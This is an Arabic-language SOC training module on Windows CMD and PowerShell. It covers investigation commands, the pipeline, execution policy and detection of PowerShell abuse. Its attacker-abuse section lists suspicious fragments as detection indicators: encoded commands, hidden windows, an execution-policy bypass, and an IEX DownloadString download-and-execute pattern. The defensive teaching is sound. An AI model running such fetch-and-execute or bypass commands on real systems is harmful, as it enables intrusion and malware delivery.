> **الهدف من الـ Section ده:**  
> هتتعلم تستخدم الـ Command Line في Windows بطريقتين: الـ CMD التقليدي والـ PowerShell. هتعرف أهم الأوامر اللي هتحتاجها في التحقيق (مين عامل Login، إيه الـ Processes الشغالة، مين بيكلم مين على الشبكة)، وهتفهم ليه الـ PowerShell نفسه من أكتر الأدوات اللي المهاجمين بيستخدموها.

---

## Table of Contents

- [Overview](#overview)
- [CMD vs PowerShell](#cmd-vs-powershell)
- [Essential CMD Commands](#essential-cmd-commands)
- [Investigation Commands in CMD](#investigation-commands-in-cmd)
- [PowerShell Basics](#powershell-basics)
- [The PowerShell Pipeline](#the-powershell-pipeline)
- [Investigation Commands in PowerShell](#investigation-commands-in-powershell)
- [Execution Policy](#execution-policy)
- [How Attackers Abuse PowerShell](#how-attackers-abuse-powershell)
- [SOC Analyst Perspective](#soc-analyst-perspective)
- [Summary](#summary)

---

## Overview

في الـ Linux Fundamentals اتعلمت أوامر زي `ls` و`cd` و`cat`. في Windows عندك اتنين Command Line:

- **Command Prompt (CMD):** القديم والبسيط، اكتب `cmd` في الـ Run.
- **PowerShell:** الحديث والأقوى، اكتب `powershell` في الـ Run.

> [!TIP]
> عشان تفتح أي واحد فيهم بصلاحيات Admin: دوّر عليه في الـ Start Menu ← كليك يمين ← **Run as administrator**. أوامر كتير (زي `netstat -b`) محتاجة صلاحيات Admin.

---

## CMD vs PowerShell

| | CMD | PowerShell |
|---|---|---|
| **سنة الظهور** | من أيام MS-DOS | 2006 |
| **الأوامر** | أوامر قصيرة زي `dir` و`copy` | **Cmdlets** بشكل `Verb-Noun` زي `Get-Process` |
| **الـ Output** | نص (Text) | **Objects** ليها Properties تقدر تفلتر بيها |
| **Scripting** | Batch Files (`.bat`) محدودة | Scripts (`.ps1`) قوية جدًا |
| **بيوصل لـ** | الملفات والأوامر الأساسية | تقريبًا كل حاجة في Windows: الـ Registry، الـ Event Logs، الـ Services، الـ Active Directory |

> [!NOTE]
> الـ PowerShell بيفهم أغلب أوامر الـ CMD المشهورة (زي `dir` و`cd` و`ipconfig`)، لأن فيه **Aliases** بتربطها بالـ Cmdlets الأصلية. يعني `dir` في PowerShell هي فعليًا `Get-ChildItem`.

---

## Essential CMD Commands

| Command | الوظيفة | المقابل في Linux |
|---|---|---|
| `dir` | يعرض محتويات الفولدر | `ls` |
| `cd <folder>` | يدخل فولدر | `cd` |
| `cd ..` | يرجع للفولدر اللي فوق | `cd ..` |
| `type <file>` | يعرض محتوى ملف | `cat` |
| `copy <src> <dst>` | ينسخ ملف | `cp` |
| `move <src> <dst>` | ينقل ملف | `mv` |
| `del <file>` | يمسح ملف | `rm` |
| `mkdir <name>` | يعمل فولدر | `mkdir` |
| `cls` | يمسح الشاشة | `clear` |
| `<command> /?` | Help للأمر | `man` أو `--help` |

### أمثلة

```cmd
dir C:\Users\ahmed\Downloads
```

بيعرض كل الملفات في فولدر الـ Downloads. `dir` هو الأمر، والـ Path بعده هو الفولدر اللي عايز تشوفه.

```cmd
dir /a /r
```

- `/a` بيعرض **كل** الملفات حتى المخفية.
- `/r` بيعرض الـ **Alternate Data Streams** المستخبية جوه الملفات.

---

## Investigation Commands in CMD

دي الأوامر اللي هتستخدمها فعلًا لما تفتح جهاز مشكوك فيه:

| Command | بيجاوب على سؤال |
|---|---|
| `whoami` | أنا شغال بأنهي مستخدم؟ |
| `whoami /priv` | الحساب ده عنده أنهي صلاحيات؟ |
| `hostname` | اسم الجهاز إيه؟ |
| `systeminfo` | نسخة Windows، آخر تحديثات، وقت آخر Boot |
| `ipconfig /all` | الـ IP والـ Subnet والـ Gateway والـ DNS والـ MAC |
| `ipconfig /displaydns` | الـ Domains اللي الجهاز سأل عنها قريب (DNS Cache) |
| `netstat -ano` | كل الاتصالات المفتوحة والـ PID بتاع كل اتصال |
| `tasklist` | كل الـ Processes الشغالة |
| `tasklist /svc` | كل Process ومعاها الـ Services اللي جواها |
| `net user` | المستخدمين المحليين على الجهاز |
| `net localgroup administrators` | مين الـ Admins على الجهاز |
| `schtasks /query /fo LIST /v` | كل الـ Scheduled Tasks بالتفاصيل |

### مثال تحقيق: مين بيكلم الإنترنت؟

```cmd
netstat -ano
```

| Flag | المعنى |
|---|---|
| `-a` | اعرض كل الاتصالات والـ Ports اللي في حالة Listening |
| `-n` | اعرض الـ IPs والـ Ports كأرقام (أسرع ومن غير DNS) |
| `-o` | اعرض الـ **PID** بتاع الـ Process صاحبة كل اتصال |

لو لقيت اتصال `ESTABLISHED` لـ IP خارجي غريب على Port زي `4444`، خد الـ PID بتاعه ودوّر عليه:

```cmd
tasklist /fi "PID eq 4312"
```

`/fi` معناه Filter، و`"PID eq 4312"` معناه هات الـ Process اللي الـ PID بتاعها يساوي 4312.

---

## PowerShell Basics

كل أمر في PowerShell اسمه **Cmdlet** وبيتكتب بشكل **Verb-Noun**:

| Verb | المعنى | مثال |
|---|---|---|
| `Get` | هات معلومات | `Get-Process` |
| `Set` | غيّر إعداد | `Set-ExecutionPolicy` |
| `New` | اعمل حاجة جديدة | `New-Item` |
| `Remove` | امسح | `Remove-Item` |
| `Start` / `Stop` | شغّل / وقّف | `Stop-Process` |

### أهم Cmdlets تبدأ بيها

| Cmdlet | الوظيفة |
|---|---|
| `Get-Help <cmdlet>` | شرح أي Cmdlet |
| `Get-Command` | كل الـ Cmdlets المتاحة |
| `Get-ChildItem` | محتويات فولدر (زي `dir`) |
| `Get-Content <file>` | محتوى ملف (زي `type`) |
| `Get-Process` | الـ Processes الشغالة |
| `Get-Service` | الـ Services وحالتها |
| `Get-LocalUser` | المستخدمين المحليين |
| `Get-LocalGroupMember Administrators` | أعضاء جروب الـ Administrators |

> [!TIP]
> الـ PowerShell مش حساس لحالة الحروف: `get-process` زي `Get-Process`. واستخدم زرار **Tab** عشان يكمّلك اسم الـ Cmdlet أو الـ Path.

---

## The PowerShell Pipeline

القوة الحقيقية في PowerShell إن الـ Output **Objects** مش نص، فتقدر تبعتها من Cmdlet للتاني بالـ Pipe `|` وتفلتر بالـ Properties.

```powershell
Get-Process | Where-Object { $_.CPU -gt 100 } | Sort-Object CPU -Descending | Select-Object -First 5 Name, Id, CPU
```

| الجزء | بيعمل إيه |
|---|---|
| `Get-Process` | يجيب كل الـ Processes |
| `Where-Object { $_.CPU -gt 100 }` | يسيب بس اللي استهلكت أكتر من 100 ثانية CPU. `$_` معناها "العنصر الحالي"، و`-gt` معناها Greater Than |
| `Sort-Object CPU -Descending` | يرتبهم من الأعلى للأقل |
| `Select-Object -First 5 Name, Id, CPU` | ياخد أول 5 ويعرض الاسم والـ PID والـ CPU بس |

```mermaid
flowchart LR
    A["Get-Process<br/>All processes"] --> B["Where-Object<br/>Filter"]
    B --> C["Sort-Object<br/>Order"]
    C --> D["Select-Object<br/>Pick columns"]
```

| Operator | المعنى |
|---|---|
| `-eq` / `-ne` | يساوي / مش يساوي |
| `-gt` / `-lt` | أكبر من / أصغر من |
| `-like` | بيطابق نمط بالـ Wildcard، زي `"*temp*"` |

---

## Investigation Commands in PowerShell

```powershell
Get-NetTCPConnection -State Established
```

بيعرض الاتصالات المفتوحة، ومعاها الـ **OwningProcess** (الـ PID). ده المقابل الحديث لـ `netstat -ano`.

```powershell
Get-Process | Where-Object { $_.Path -like "*\AppData\*" } | Select-Object Name, Id, Path
```

بيدوّر على أي Process شغالة من فولدر `AppData`، وده مكان مايفروضش برامج كتير تشتغل منه.

```powershell
Get-WinEvent -LogName Security -MaxEvents 20
```

بيعرض آخر 20 Event في الـ Security Log (محتاج Admin).

```powershell
Get-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
```

بيعرض البرامج المسجلة في الـ Run Key بتاع المستخدم الحالي، يعني اللي بتشتغل مع كل Login.

---

## Execution Policy

الـ **Execution Policy** بتحدد هل PowerShell يسمح بتشغيل Scripts (`.ps1`) ولا لأ.

| Policy | المعنى |
|---|---|
| **Restricted** | مفيش Scripts خالص (الافتراضي على Windows Client) |
| **RemoteSigned** | الـ Scripts المحلية تشتغل، واللي نازلة من الإنترنت لازم تكون موقّعة |
| **AllSigned** | أي Script لازم يكون موقّع |
| **Bypass** | كل حاجة تشتغل من غير أي تحذير |

> [!WARNING]
> الـ Execution Policy **مش Security Boundary**، ودي حاجة Microsoft نفسها بتقولها. أي مستخدم يقدر يتخطاها بسهولة، زي إنه يشغّل `powershell -ExecutionPolicy Bypass`. هي موجودة عشان تمنع تشغيل Script بالغلط، مش عشان توقف مهاجم.

---

## How Attackers Abuse PowerShell

الـ PowerShell موجود على كل جهاز Windows وموثوق فيه، فالمهاجمين بيستخدموه بدل ما يجيبوا أدوات من برة. الأسلوب ده اسمه **Living off the Land**.

أشهر العلامات في الـ Command Line:

| العلامة | مثال | ليه مشبوهة |
|---|---|---|
| **Encoded Command** | `powershell -enc SQBFAFgA...` | الأمر متشفّر Base64 عشان محدش يقراه بسهولة |
| **Hidden Window** | `-WindowStyle Hidden` | المستخدم مايشوفش أي نافذة |
| **Bypass Policy** | `-ExecutionPolicy Bypass` | تخطي الـ Policy |
| **Download and Execute** | `IEX (New-Object Net.WebClient).DownloadString('http://...')` | بينزّل Script من الإنترنت ويشغّله في الـ Memory على طول |
| **No Profile** | `-NoProfile` أو `-nop` | بيتجنب أي إعدادات أو Logging في الـ Profile |

```mermaid
flowchart LR
    A["Phishing document"] --> B["Macro runs powershell.exe<br/>-nop -w hidden -enc ..."]
    B --> C["Downloads script from attacker server"]
    C --> D["Runs it in memory<br/>No file on disk"]
```

> [!IMPORTANT]
> ده مش معناه إن PowerShell شر. الـ Admins بيستخدموه طول اليوم. اللي بيفرّق هو **مين شغّله** (Parent Process) و**الـ Command Line كان فيه إيه**.

---

## SOC Analyst Perspective

| Threat | MITRE ATT&CK Reference |
|---|---|
| تشغيل أوامر أو Scripts بالـ PowerShell | T1059.001 - Command and Scripting Interpreter: PowerShell |
| تشغيل أوامر بالـ CMD | T1059.003 - Command and Scripting Interpreter: Windows Command Shell |
| إخفاء الأوامر بالـ Base64 Encoding | T1027 - Obfuscated Files or Information |

### Detection & Best Practices

- فعّل **PowerShell Script Block Logging**، وراقب **Event ID 4104** في الـ Log اللي اسمه `Microsoft-Windows-PowerShell/Operational`. ده بيسجّل محتوى الـ Script نفسه حتى لو كان Encoded.
- فعّل **Process Creation Auditing** مع تسجيل الـ Command Line، وراقب **Event ID 4688**.
- اعمل Alert على `powershell.exe` لما الـ Parent بتاعه يكون `winword.exe` أو `excel.exe` أو `outlook.exe`.
- أي Command Line فيه `-enc` أو `DownloadString` أو `IEX` يستاهل تحقيق فوري.

> [!TIP]
> لما تلاقي أمر `-enc` في Alert، فك الـ Base64 في أداة زي **CyberChef** (From Base64 وبعدها Decode text بـ UTF-16LE، لأن PowerShell بيستخدم الـ Encoding ده). هتلاقي الأمر الحقيقي اللي المهاجم كان عايز يخبيه.

---

## Summary

- Windows فيه Command Line اتنين: **CMD** البسيط و**PowerShell** الحديث اللي بيتعامل مع **Objects**.
- أوامر الـ CMD الأساسية (`dir`، `cd`، `type`، `copy`، `del`) ليها مقابل مباشر في Linux.
- أوامر التحقيق الأهم: `whoami`، `systeminfo`، `ipconfig /all`، `netstat -ano`، `tasklist`، `net localgroup administrators`، `schtasks`.
- الـ PowerShell بيستخدم **Cmdlets** بشكل **Verb-Noun**، والـ **Pipeline** (`|`) مع `Where-Object` و`Select-Object` بيخليك تفلتر بالـ Properties.
- الـ **Execution Policy** بتمنع تشغيل Scripts بالغلط، لكنها **مش Security Boundary** وسهل تتخطى.
- المهاجمين بيستخدموا PowerShell (**Living off the Land**) بأوامر Encoded ومخفية بتنزّل Scripts وتشغّلها في الـ Memory.
- الـ Detection بيعتمد على **Event ID 4104** (Script Block Logging) و**4688** (Process Creation)، وعلى مراقبة الـ Parent Process والـ Command Line.
